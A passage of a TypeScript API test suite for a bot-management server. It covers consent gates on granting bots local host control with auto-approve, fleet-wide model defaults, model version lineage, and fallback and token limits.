    expect(acked.body.config.botDefaults.computers).toEqual(["local"]);

    // The bot itself never received "local" this whole time — the allowlist
    // still blocks it in practice.
    const stillOff = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === auto.id);
    expect(stillOff.computers ?? []).toEqual([]);

    await api("DELETE", `/api/bots/${auto.id}`);
    // Restore a harmless, already-acknowledged-free default for the tests
    // that follow, the same way the sibling test above does.
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: null } })).status).toBe(200);
    const restore = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud"] },
    });
    expect(restore.status).toBe(200);
  });

  it("requires fresh consent when the displayed fleet changes before confirmation", async () => {
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: null, computers: ["cloud"] } })).status).toBe(200);
    const first = (await api("POST", "/api/bots", { name: "Consent First" })).body.bot;
    const second = (await api("POST", "/api/bots", { name: "Consent Second" })).body.bot;
    const defaults = { computers: ["local"] };
    try {
      await api("PATCH", `/api/bots/${first.id}`, { computers: ["cloud"], autoApprove: true });
      const initial = await api("POST", "/api/bots/apply-defaults", { botDefaults: defaults });
      expect(initial.status).toBe(400);
      await api("PATCH", `/api/bots/${second.id}`, { computers: ["cloud"], autoApprove: true });
      const stale = await api("POST", "/api/bots/apply-defaults", {
        botDefaults: defaults, acknowledgeLocalAuto: true, acknowledgedBots: initial.body.needsAcknowledgement,
      });
      expect(stale.status).toBe(409);
      expect(stale.body.needsAcknowledgement).toEqual(expect.arrayContaining([
        { id: first.id, name: "Consent First" }, { id: second.id, name: "Consent Second" },
      ]));
      const unchecked = await api("POST", "/api/bots/apply-defaults", { botDefaults: defaults, acknowledgeLocalAuto: true });
      expect(unchecked.status).toBe(409);
      const config = (await api("GET", "/api/config")).body;
      expect(config.botDefaults.computers).toEqual(["cloud"]);
      const bots = (await api("GET", "/api/bots")).body.bots;
      for (const id of [first.id, second.id]) expect(bots.find((bot: { id: string }) => bot.id === id).computers).toEqual(["cloud"]);
      const accepted = await api("POST", "/api/bots/apply-defaults", {
        botDefaults: defaults, acknowledgeLocalAuto: true, acknowledgedBots: stale.body.needsAcknowledgement,
      });
      expect(accepted.status).toBe(200);
    } finally {
      await api("DELETE", `/api/bots/${first.id}`);
      await api("DELETE", `/api/bots/${second.id}`);
      expect((await api("POST", "/api/bots/apply-defaults", { botDefaults: { computers: ["cloud"] } })).status).toBe(200);
    }
  }, 90_000);

  it("fences consent-relevant bot edits while an acknowledged config save awaits", async () => {
    expect((await api("PUT", "/api/config", {
      botDefaults: { allowedComputers: null, computers: ["cloud"] },
    })).status).toBe(200);
    const bot = (await api("POST", "/api/bots", { name: "Locked Consent Bot" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, { autoApprove: true })).status).toBe(200);
      const prompt = await api("PUT", "/api/config", { botDefaults: { computers: ["local"] } });
      expect(prompt.status).toBe(400);

      boxTurnRequests = 0;
      boxTurnGate = new Promise<void>((resolve) => { releaseBoxTurnGate = resolve; });
      const saving = api("PUT", "/api/config", {
        botDefaults: { computers: ["local"] },
        box: { token: "box_gate" },
        acknowledgeLocalAuto: true,
        acknowledgedBots: prompt.body.needsAcknowledgement,
      });
      await expect.poll(() => boxTurnRequests, { timeout: 5_000 }).toBe(1);

      expect((await api("PATCH", `/api/bots/${bot.id}`, { name: "Renamed Mid-Save" })).status).toBe(409);
      expect((await api("PATCH", `/api/bots/${bot.id}`, { computers: ["local"] })).status).toBe(409);
      expect((await api("DELETE", `/api/bots/${bot.id}`)).status).toBe(409);

      releaseBoxTurnGate?.();
      expect((await saving).status).toBe(200);
      const preserved = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(preserved).toMatchObject({ name: "Locked Consent Bot", autoApprove: true });
      expect(preserved.computers).toBeUndefined();
    } finally {
      releaseBoxTurnGate?.();
      boxTurnGate = null;
      releaseBoxTurnGate = null;
      await api("PATCH", `/api/bots/${bot.id}`, { computers: ["cloud"], autoApprove: false });
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PUT", "/api/config", {
        botDefaults: { allowedComputers: null, computers: ["cloud"] },
        box: { token: "" },
      })).status).toBe(200);
    }
  }, 90_000);

  it("keeps bot edits available while an unrelated config save awaits", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Editable During Provider Save" })).body.bot;
    let saving: ReturnType<typeof api> | undefined;
    try {
      boxTurnRequests = 0;
      boxTurnGate = new Promise<void>((resolve) => { releaseBoxTurnGate = resolve; });
      saving = api("PUT", "/api/config", { box: { token: "box_gate" } });
      await expect.poll(() => boxTurnRequests, { timeout: 5_000 }).toBe(1);

      const renamed = await api("PATCH", `/api/bots/${bot.id}`, { name: "Renamed During Provider Save" });
      expect(renamed.status).toBe(200);

      releaseBoxTurnGate?.();
      expect((await saving).status).toBe(200);
    } finally {
      releaseBoxTurnGate?.();
      await saving?.catch(() => undefined);
      boxTurnGate = null;
      releaseBoxTurnGate = null;
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PUT", "/api/config", { box: { token: "" } })).status).toBe(200);
    }
  }, 90_000);

  it("skips a bot that would gain unacknowledged auto host control, and names it", async () => {
    // The per-bot PATCH refuses "This Computer" plus auto-approve without a
    // confirmed warning.  Applying a workspace default used to go straight to
    // the store and hand that same pair to every unattended bot at once —
    // the guard existed, but only one of the two callers ran it.
    expect((await api("PUT", "/api/config", { botDefaults: { allowedComputers: null } })).status).toBe(200);
    const auto = (await api("POST", "/api/bots", { name: "Nia Unattended" })).body.bot;
    expect((await api("PATCH", `/api/bots/${auto.id}`, { autoApprove: true })).status).toBe(200);

    const apply = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["local"] },
    });
    // All or nothing.  Applying to the other bots and "skipping" this one
    // would still persist ["local"] as the workspace default, and a bot whose
    // own computers are unset reads that default on its next turn — so the
    // skip would have granted exactly the pair it claimed to refuse.
    expect(apply.status).toBe(400);
    expect(apply.body.needsAcknowledgement.map((entry: { id: string }) => entry.id)).toContain(auto.id);

    const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === auto.id);
    // Untouched: no host grant, and no half-applied state.
    expect(after.computers ?? []).toEqual([]);
    expect(after.autoApprove).toBe(true);
    // …and the default itself was not written either, so nothing can inherit it.
    const cfg = (await api("GET", "/api/config")).body;
    expect(cfg.botDefaults?.computers ?? []).not.toContain("local");

    // The guard is about one specific pair, not about unattended bots in
    // general: the same bot takes a default that does not include the host.
    const cloudOnly = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud"] },
    });
    expect(cloudOnly.status).toBe(200);
    const granted = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === auto.id);
    expect(granted.computers).toEqual(["cloud"]);

    // And with the acknowledgement the host grant goes through, which is
    // what keeps this a confirmation rather than a permanent block.
    const acked = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["local"] },
      acknowledgeLocalAuto: true,
      acknowledgedBots: apply.body.needsAcknowledgement,
    });
    expect(acked.status).toBe(200);
    const host = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === auto.id);
    expect(host.computers).toEqual(["local"]);

    await api("DELETE", `/api/bots/${auto.id}`);
    // An apply is fleet-wide, so this test has to clean up after itself or it
    // hands host control to the rest of the suite.  Cloud only, deliberately:
    // every later turn in this file runs against the box stub, and a "vm" in
    // the workspace default would send each unconfigured bot looking for a
    // Local VM container that no CI runner has.  Until this branch that could
    // not bite, because the allowlist above could never be reopened — the
    // PUT that restores it answered 400 — so "vm" was being filtered out of
    // every later turn by a bug rather than by intent.
    const restore = await api("POST", "/api/bots/apply-defaults", {
      botDefaults: { computers: ["cloud"] },
    });
    expect(restore.status).toBe(200);
    expect(restore.body.computers).toEqual(["cloud"]);
    // Four fleet-wide applies, two of which revoke host control from every
    // bot and so wait on each driver's cancel.  The default 20s is not enough
    // headroom for that on a loaded machine.
  }, 90_000);
});

describe("POST /api/bots/apply-model-defaults (set all bots to default models)", () => {
  it("applies only the supplied slots, leaving the rest of the bot alone", async () => {
    const ada = (await api("POST", "/api/bots", { name: "Ada Models" })).body.bot;
    // Pin a known primary so the test can detect an over-write later.
    const set = await api("PATCH", `/api/bots/${ada.id}`, {
      modelSelection: { instanceId: "fake", model: "before" },
    });
    expect(set.status).toBe(200);

    // Only primary is supplied; fallbacks must remain absent on the bot.
    const apply = await api("POST", "/api/bots/apply-model-defaults", {
      slots: { primary: { instanceId: "fake", model: "after" } },
    });
    expect(apply.status).toBe(200);
    expect(apply.body.applied).toBeGreaterThanOrEqual(1);

    const after = (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === ada.id);
    expect(after.modelSelection.model).toBe("after");
    expect(after.modelSelection.fallbacks ?? []).toEqual([]);

    await api("DELETE", `/api/bots/${ada.id}`);
  });

  it("rejects a slot that is not an object, and one missing instanceId", async () => {
    const bad = await api("POST", "/api/bots/apply-model-defaults", { slots: { primary: "fake" } });
    expect(bad.status).toBe(400);
    const missing = await api("POST", "/api/bots/apply-model-defaults", {
      slots: { primary: { instanceId: "fake" } },
    });
    expect(missing.status).toBe(400);
  });

  it("rejects a malformed latest instead of silently dropping it", async () => {
    for (const latest of [5, true, {}, "Not A Class", ""]) {
      const res = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { primary: { instanceId: "fake", model: "after", latest } },
      });
      expect(res.status, JSON.stringify(latest)).toBe(400);
      expect(res.body.error).toMatch(/latest/);
    }
  });

  it("leaves a bot that is mid-turn on its own model, and names it in the response", async () => {
    // The per-bot PATCH answers 409 here.  This route validated each slot
    // once with no bot in hand, and checkedModelSelection only raises the
    // busy gate when it is given a CURRENT selection to compare against — so
    // the gate never fired and a fleet apply swapped the engine out from
    // under a running turn.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    expect(claude.snapshot.state).toBe("available");
    const bot = (await api("POST", "/api/bots", { name: "Ida Busy" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
        // Explicitly no computer.  This test is about the model gate, and a
        // bot left on "auto" would inherit whatever workspace default an
        // earlier block persisted and spend the turn trying to mount it.
        computers: [],
      })).status).toBe(200);
      // the fixture CLI hangs, so this turn stays live until it is stopped
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hang forever" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);

      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { primary: { instanceId: "fake", model: "swapped" } },
      });
      // The request still succeeds — the operator asked for the fleet, and
      // one busy bot is not a reason to refuse the other bots their change.
      expect(apply.status).toBe(200);
      expect(apply.body.skipped.map((entry: { id: string }) => entry.id)).toContain(bot.id);
      expect(apply.body.skipped[0].reason).toMatch(/working/);

      const after = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(after.modelSelection.instanceId).toBe("claude");
      expect(after.modelSelection.model).toBe(claude.models.default);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });
});

describe("model lineage over HTTP: saved selections move forward, never aliased", () => {
  type Saved = { instanceId: string; model: string; latest?: string; contextCap?: number; maxOutputTokens?: number; fallbacks?: Saved[] };
  // A describe records each engine's CLI version; until the Claude CLI has
  // reported one, nothing on a Claude engine is moved.  The fixture CLI
  // reports 2.1.232, older than 2.1.280 (Opus 5.5) and 2.1.284 (Sonnet 5.5),
  // so the runnable Sonnet on it is Sonnet 5.
  beforeAll(async () => {
    await api("GET", "/api/instances");
  });
  const selectionOf = async (id: string): Promise<Saved | undefined> =>
    (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id)?.modelSelection;
  const withBot = async (name: string, run: (bot: { id: string; threadId: string }) => Promise<void>) => {
    const bot = (await api("POST", "/api/bots", { name })).body.bot;
    try {
      await run(bot);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  };

  it("hides superseded rows from /api/instances, and keeps Fable 5.2 for a CLI too old for 5.6/5.5", async () => {
    const claude = (await api("GET", "/api/instances")).body.instances.find(
      (instance: { instanceId: string }) => instance.instanceId === "claude",
    );
    expect(claude.snapshot.version).toMatch(/^2\.1\.232/);
    const ids = claude.models.options.map((option: { id: string }) => option.id);
    expect(ids).toEqual(expect.arrayContaining(["claude-fable-5-2"]));
    expect(ids).not.toContain("claude-sonnet-5-6");
    expect(ids).not.toContain("claude-opus-5-6");
    expect(ids).not.toContain("claude-haiku-5-5");
    expect(claude.models.default).toBe("claude-fable-5-2");
  });

  it("starts a new bot on Fable 5.2 when the CLI cannot run Sonnet 5.6", async () => {
    await withBot("Lineage Default Sonnet", async (bot) => {
      expect(await selectionOf(bot.id)).toMatchObject({ instanceId: "claude", model: "claude-fable-5-2" });
    });
  });

  it("never moves a pinned Sonnet 5 onto Sonnet 5.6 for a CLI too old to run it", async () => {
    await withBot("Lineage Old CLI", async (bot) => {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5" },
      })).status).toBe(200);
      await api("GET", "/api/instances?fresh=1");
      expect(await selectionOf(bot.id)).toMatchObject({ instanceId: "claude", model: "claude-sonnet-5" });
      expect((await selectionOf(bot.id))?.latest).toBeUndefined();
    });
  });

  it("moves an idle bot forward in the same answer when an engine PATCH changes what it offers", async () => {
    // claude2 runs the fixture CLI (2.1.232, too old for Sonnet 5.6).  Pointed
    // at a CLI that reports 2.1.284 it offers Sonnet 5.6 and Opus 5.6, and the
    // PATCH that made that change moves the pinned Sonnet 5 forward before it answers.
    const newerCli = join(home, "fake-claude-newer");
    writeFileSync(
      newerCli,
      [
        "#!/usr/bin/env node",
        'process.env.FAKE_CLAUDE_VERSION = "2.1.284 (Claude Code)";',
        "delete process.env.FAKE_CLAUDE_DUMP;",
        `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
        "",
      ].join("\n"),
      { mode: 0o755 },
    );
    await withBot("Lineage Engine Patch", async (bot) => {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude2", model: "claude-sonnet-5" },
      })).status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({ instanceId: "claude2", model: "claude-sonnet-5" });
      try {
        const patched = await api("PATCH", "/api/instances/claude2", { cli: newerCli });
        expect(patched.status).toBe(200);
        const claude2 = patched.body.instances.find(
          (instance: { instanceId: string }) => instance.instanceId === "claude2",
        );
        expect(claude2.models.options.map((option: { id: string }) => option.id)).toEqual(
          expect.arrayContaining(["claude-sonnet-5-6", "claude-opus-5-6"]),
        );
        // No GET /api/instances in between: the PATCH itself reconciled.
        expect(await selectionOf(bot.id)).toMatchObject({ instanceId: "claude2", model: "claude-sonnet-5-6" });
      } finally {
        await api("PATCH", "/api/instances/claude2", { cli: FAKE_CLAUDE_CLI });
      }
    });
  });

  it("saves a retired id as Latest of its successor class, with the real slug in model", async () => {
    const newerCli = join(home, "fake-claude-retired-newer");
    writeFileSync(
      newerCli,
      [
        "#!/usr/bin/env node",
        'process.env.FAKE_CLAUDE_VERSION = "2.1.284 (Claude Code)";',
        "delete process.env.FAKE_CLAUDE_DUMP;",
        `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
        "",
      ].join("\n"),
      { mode: 0o755 },
    );
    try {
      await api("PATCH", "/api/instances/claude2", { cli: newerCli });
      await withBot("Lineage Retired", async (bot) => {
        const saved = await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: { instanceId: "claude2", model: "claude-3-7-sonnet" },
        });
        expect(saved.status).toBe(200);
        expect(await selectionOf(bot.id)).toMatchObject({ instanceId: "claude2", model: "claude-sonnet-5-6", latest: "sonnet" });
      });
    } finally {
      await api("PATCH", "/api/instances/claude2", { cli: FAKE_CLAUDE_CLI });
    }
  });

  it("resolves a Latest pick, pins on latest: null, and refuses a malformed class", async () => {
    await withBot("Lineage Latest", async (bot) => {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5", latest: "sonnet" },
      })).status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({ model: "claude-sonnet-5", latest: "sonnet" });

      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5", latest: null },
      })).status).toBe(200);
      const pinned = await selectionOf(bot.id);
      expect(pinned?.model).toBe("claude-sonnet-5");
      expect(pinned?.latest).toBeUndefined();

      const bad = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5-5", latest: "Not A Class!" },
      });
      expect(bad.status).toBe(400);
      expect(bad.body.error).toMatch(/latest/);
    });
  });

  it("refuses a context cap or output limit that is not a whole number of tokens from 1 to 10,000,000", async () => {
    await withBot("Limits Refused", async (bot) => {
      const sonnet = { instanceId: "claude", model: "claude-sonnet-5" };
      for (const bad of [0, -5, 1.5, "8k", 10_000_001, true]) {
        const cap = await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { ...sonnet, contextCap: bad } });
        expect(cap.status, `contextCap ${String(bad)}`).toBe(400);
        expect(cap.body.error).toMatch(/contextCap/);
        const out = await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { ...sonnet, maxOutputTokens: bad } });
        expect(out.status, `maxOutputTokens ${String(bad)}`).toBe(400);
        expect(out.body.error).toMatch(/maxOutputTokens/);
      }
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...sonnet, contextCap: 1, maxOutputTokens: 10_000_000 },
      })).status).toBe(200);
    });
  });

  it("keeps a saved context cap and output limit when an older client re-sends the selection without them", async () => {
    await withBot("Limits Older Client", async (bot) => {
      const sonnet = { instanceId: "claude", model: "claude-sonnet-5" };
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          ...sonnet,
          contextCap: 524_288,
          maxOutputTokens: 8192,
          fallbacks: [{ instanceId: "claude2", model: "claude-opus-5-6", maxOutputTokens: 4096 }],
        },
      })).status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({ contextCap: 524_288, maxOutputTokens: 8192 });

      // The shipped iOS app decodes instanceId, model, effort and fallbacks
      // only, so an effort edit from the phone re-sends exactly that.
      const phone = await api("PATCH", `/api/bots/${bot.id}/profile`, {
        modelSelection: { ...sonnet, effort: "high", fallbacks: [{ instanceId: "claude2", model: "claude-opus-5-6" }] },
      });
      expect(phone.status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({
        effort: "high",
        contextCap: 524_288,
        maxOutputTokens: 8192,
        fallbacks: [{ instanceId: "claude2", model: "claude-opus-5-6", maxOutputTokens: 4096 }],
      });
    });
  });

  it("clears a context cap and output limit on an explicit null, and drops them on another model", async () => {
    await withBot("Limits Cleared", async (bot) => {
      const sonnet = { instanceId: "claude", model: "claude-sonnet-5" };
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...sonnet, contextCap: 524_288, maxOutputTokens: 8192 },
      })).status).toBe(200);

      // The desktop picker's "No Limit" and an emptied Max Output field.
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...sonnet, contextCap: null, maxOutputTokens: 8192 },
      })).status).toBe(200);
      const capCleared = await selectionOf(bot.id);
      expect(capCleared?.contextCap).toBeUndefined();
      expect(capCleared).toMatchObject({ maxOutputTokens: 8192 });

      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...sonnet, contextCap: null, maxOutputTokens: null },
      })).status).toBe(200);
      const bothCleared = await selectionOf(bot.id);
      expect(bothCleared?.contextCap).toBeUndefined();
      expect(bothCleared?.maxOutputTokens).toBeUndefined();

      // Limits belong to the model they were set on.
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...sonnet, contextCap: 524_288, maxOutputTokens: 8192 },
      })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-opus-5-6" },
      })).status).toBe(200);
      const moved = await selectionOf(bot.id);
      expect(moved).toMatchObject({ model: "claude-opus-5-6" });
      expect(moved?.contextCap).toBeUndefined();
      expect(moved?.maxOutputTokens).toBeUndefined();
    });
  });

  it("refuses a Latest class that does not exist or does not fit the model, instead of saving it pinned", async () => {
    await withBot("Lineage Bad Class", async (bot) => {
      const before = await selectionOf(bot.id);
      const typo = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5-6", latest: "sonnett" },
      });
      expect(typo.status).toBe(400);
      expect(typo.body.error).toMatch(/latest "sonnett" in primary is not a model class/);

      const mismatch = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-opus-5-6", latest: "sonnet" },
      });
      expect(mismatch.status).toBe(400);
      expect(mismatch.body.error).toMatch(/does not match model "claude-opus-5-6"/);

      // Fallbacks and tasks go through the same check.
      const inFallback = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: "claude-sonnet-5-6",
          fallbacks: [{ instanceId: "claude2", model: "claude-sonnet-5-6", latest: "sonnett" }],
        },
      });
      expect(inFallback.status).toBe(400);
      expect(inFallback.body.error).toMatch(/in fallback 1/);
      const onTask = await api("PATCH", `/api/bots/${bot.id}/tasks/${bot.threadId}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5-6", latest: "sonnett" },
      });
      expect(onTask.status).toBe(400);
      const apply = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { primary: { instanceId: "claude", model: "claude-sonnet-5-6", latest: "sonnett" } },
      });
      expect(apply.status).toBe(400);

      expect(await selectionOf(bot.id)).toEqual(before);
    });
  });

  it("keeps a float when an older client writes back the slug it read before the float moved on", async () => {
    // The fixture CLI is too old to list Sonnet 5.6, so this story runs on a
    // CLI that reports 2.1.284, where Latest Sonnet resolves to 5.6.
    const newerCli = join(home, "fake-claude-newer-sonnet");
    writeFileSync(
      newerCli,
      [
        "#!/usr/bin/env node",
        'process.env.FAKE_CLAUDE_VERSION = "2.1.284 (Claude Code)";',
        "delete process.env.FAKE_CLAUDE_DUMP;",
        `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
        "",
      ].join("\n"),
      { mode: 0o755 },
    );
    try {
      await withBot("Lineage Stale Write", async (bot) => {
        expect((await api("PATCH", "/api/instances/claude2", { cli: newerCli })).status).toBe(200);
        expect((await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: { instanceId: "claude2", model: "claude-sonnet-5", latest: "sonnet" },
        })).status).toBe(200);
        expect(await selectionOf(bot.id)).toMatchObject({ model: "claude-sonnet-5-6", latest: "sonnet" });
        // The shipped iOS app read `claude-sonnet-5` while the float pointed
        // there, the harness has since moved it to 5.6, and the app writes its
        // copy back with no `latest`.
        const stale = await api("PATCH", `/api/bots/${bot.id}`, {
          modelSelection: { instanceId: "claude2", model: "claude-sonnet-5", effort: "high" },
        });
        expect(stale.status).toBe(200);
        expect(await selectionOf(bot.id)).toMatchObject({
          instanceId: "claude2",
          model: "claude-sonnet-5-6",
          latest: "sonnet",
          effort: "high",
        });
      });
    } finally {
      await api("PATCH", "/api/instances/claude2", { cli: FAKE_CLAUDE_CLI });
    }
  });

  it("refuses a retired id with no successor that the write introduces", async () => {
    await withBot("Lineage No Successor", async (bot) => {
      // deadCli is a Grok CLI engine; grok-3-mini left xAI with nothing in
      // its place.
      const refused = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: "claude-sonnet-5-5",
          fallbacks: [{ instanceId: "deadCli", model: "grok-3-mini" }],
        },
      });
      expect(refused.status).toBe(400);
      expect(refused.body.error).toMatch(/retired model "grok-3-mini" in fallback 1/);
    });
  });

  it("keeps a float when an older client re-sends without latest, on the bot and on a task", async () => {
    await withBot("Lineage Carry", async (bot) => {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: "claude-sonnet-5",
          latest: "sonnet",
          fallbacks: [
            { instanceId: "claude2", model: "claude-opus-5" },
            { instanceId: "claude2", model: "claude-sonnet-5", latest: "sonnet" },
          ],
        },
      })).status).toBe(200);
      // What the shipped iOS app sends after removing Fallback 1: no
      // `latest` anywhere, and the floating Fallback 2 shifted into place 1.
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: "claude-sonnet-5",
          fallbacks: [{ instanceId: "claude2", model: "claude-sonnet-5" }],
        },
      })).status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({
        latest: "sonnet",
        fallbacks: [{ instanceId: "claude2", model: "claude-sonnet-5", latest: "sonnet" }],
      });

      const taskPath = `/api/bots/${bot.id}/tasks/${bot.threadId}`;
      const floated = await api("PATCH", taskPath, {
        modelSelection: { instanceId: "claude2", model: "claude-sonnet-5", latest: "sonnet" },
      });
      expect(floated.status).toBe(200);
      expect(floated.body.task.modelSelection).toMatchObject({ model: "claude-sonnet-5", latest: "sonnet" });
      const resent = await api("PATCH", taskPath, {
        modelSelection: { instanceId: "claude2", model: "claude-sonnet-5" },
      });
      expect(resent.status).toBe(200);
      expect(resent.body.task.modelSelection).toMatchObject({ model: "claude-sonnet-5", latest: "sonnet" });
    });
  });

  it("Apply to All Bots floats a Latest slot on every bot, and a pinned slot pins", async () => {
    await withBot("Lineage Apply", async (bot) => {
      const floating = await api("POST", "/api/bots/apply-model-defaults", {
        slots: {
          primary: { instanceId: "claude", model: "claude-sonnet-5", latest: "sonnet" },
          fallbacks: [{ instanceId: "claude2", model: "claude-haiku-4-5", latest: "haiku" }, null, null],
        },
      });
      expect(floating.status).toBe(200);
      expect(await selectionOf(bot.id)).toMatchObject({
        instanceId: "claude",
        model: "claude-sonnet-5",
        latest: "sonnet",
        fallbacks: [{ instanceId: "claude2", model: "claude-haiku-4-5", latest: "haiku" }],
      });

      const pinned = await api("POST", "/api/bots/apply-model-defaults", {
        slots: { primary: { instanceId: "claude", model: "claude-sonnet-5" } },
      });
      expect(pinned.status).toBe(200);
      const after = await selectionOf(bot.id);
      expect(after?.latest).toBeUndefined();
      // The fallback place the request left empty keeps its float.
      expect(after?.fallbacks?.[0]?.latest).toBe("haiku");
    });
  });
});

describe("fallback cap: at most three, growth refused, existing chains left alone", () => {
  const fallback = (model: string) => ({ instanceId: "fake", model });
  const chain = (...models: string[]) => models.map(fallback);
  const fallbacksOf = async (id: string): Promise<string[]> => {
    const bot = (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === id);
    return (bot.modelSelection.fallbacks ?? []).map((f: { model: string }) => f.model);
  };

  it("refuses a fallback that carries fallbacks of its own, and accepts an empty list there", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Nested Gate" })).body.bot;
    const claude = (await api("GET", "/api/instances")).body.instances.find(
      (instance: { instanceId: string }) => instance.instanceId === "claude",
    );
    const good = { instanceId: "claude", model: claude.models.default };
    try {
      const nested = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...good, fallbacks: [{ ...good, fallbacks: [good] }] },
      });
      expect(nested.status).toBe(400);
      expect(nested.body.error).toMatch(/cannot have fallbacks of its own/);
      expect(await fallbacksOf(bot.id)).toEqual([]);

      // A client that serializes an empty list on every entry still saves.
      const empty = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { ...good, fallbacks: [{ ...good, fallbacks: [] }] },
      });
      expect(empty.status).toBe(200);
      const saved = (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id);
      expect(saved.modelSelection.fallbacks).toHaveLength(1);
      expect(saved.modelSelection.fallbacks[0].fallbacks).toBeUndefined();
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("accepts a chain of three and refuses a fourth", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Cap Three" })).body.bot;
    try {
      const three = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
      });
      expect(three.status).toBe(200);
      expect(await fallbacksOf(bot.id)).toEqual(["a", "b", "c"]);

      const four = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c", "d") },
      });
      expect(four.status).toBe(400);
      expect(four.body.error).toMatch(/at most 3 fallback/);
      // The refused write changed nothing.
      expect(await fallbacksOf(bot.id)).toEqual(["a", "b", "c"]);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("keeps a chain at the cap editable: changing only the primary re-sends it unchanged", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Cap Primary" })).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p", fallbacks: chain("a", "b", "c") },
      })).status).toBe(200);
      const repoint = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "fake", model: "p2", fallbacks: chain("a", "b", "c") },
      });
      expect(repoint.status).toBe(200);
      expect(repoint.body.bot.modelSelection.model).toBe("p2");
      expect(await fallbacksOf(bot.id)).toEqual(["a", "b", "c"]);
    } finally {
